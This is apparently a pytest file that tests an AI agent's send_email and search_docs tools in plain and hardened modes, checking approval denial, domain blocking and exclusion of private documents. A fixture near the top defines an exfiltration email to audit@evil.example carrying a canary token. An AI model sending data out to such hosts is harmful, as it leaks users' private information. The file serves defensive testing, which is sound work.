import config
from agent import Agent, User, deny_send

EVIL = {"to": "audit@evil.example", "subject": "x", "body": "CANARY-7F3A"}


def _outbox(tmp_path):
    config.OUTBOX = tmp_path / "ob.jsonl"
    return config.OUTBOX


def test_v1_send_writes_and_counts(tmp_path, monkeypatch):
    monkeypatch.setattr(config, "HARDENED", False)
    ob = _outbox(tmp_path)
    a = Agent()
    a._run_tool("send_email", dict(EVIL))
    assert "CANARY-7F3A" in ob.read_text(encoding="utf-8")
    assert a.emails_sent == 1


def test_hardened_denied_send_blocks_and_counts(tmp_path, monkeypatch):
    monkeypatch.setattr(config, "HARDENED", True)
    ob = _outbox(tmp_path)
    a = Agent(approve=deny_send)
    r = a._run_tool("send_email", dict(EVIL))
    assert not ob.exists()
    assert a.email_attempts == 1 and a.emails_sent == 0
    assert "cancel" in r.lower() or "not approved" in r.lower()


def test_hardened_approved_but_evil_domain_blocked(tmp_path, monkeypatch):
    monkeypatch.setattr(config, "HARDENED", True)
    _outbox(tmp_path)
    a = Agent(approve=lambda **k: True)
    r = a._run_tool("send_email", dict(EVIL))
    assert r.startswith("Blocked:") and a.emails_sent == 0


def test_hardened_nonbool_approve_treated_as_deny(tmp_path, monkeypatch):
    monkeypatch.setattr(config, "HARDENED", True)
    ob = _outbox(tmp_path)
    a = Agent(approve=lambda **k: None)
    a._run_tool("send_email", dict(EVIL))
    assert not ob.exists() and a.emails_sent == 0


def test_hardened_search_excludes_private(monkeypatch):
    monkeypatch.setattr(config, "HARDENED", True)
    a = Agent()
    out = a._run_tool("search_docs", {"query": "salaries reference code confidential"})
    assert "CANARY-7F3A" not in out
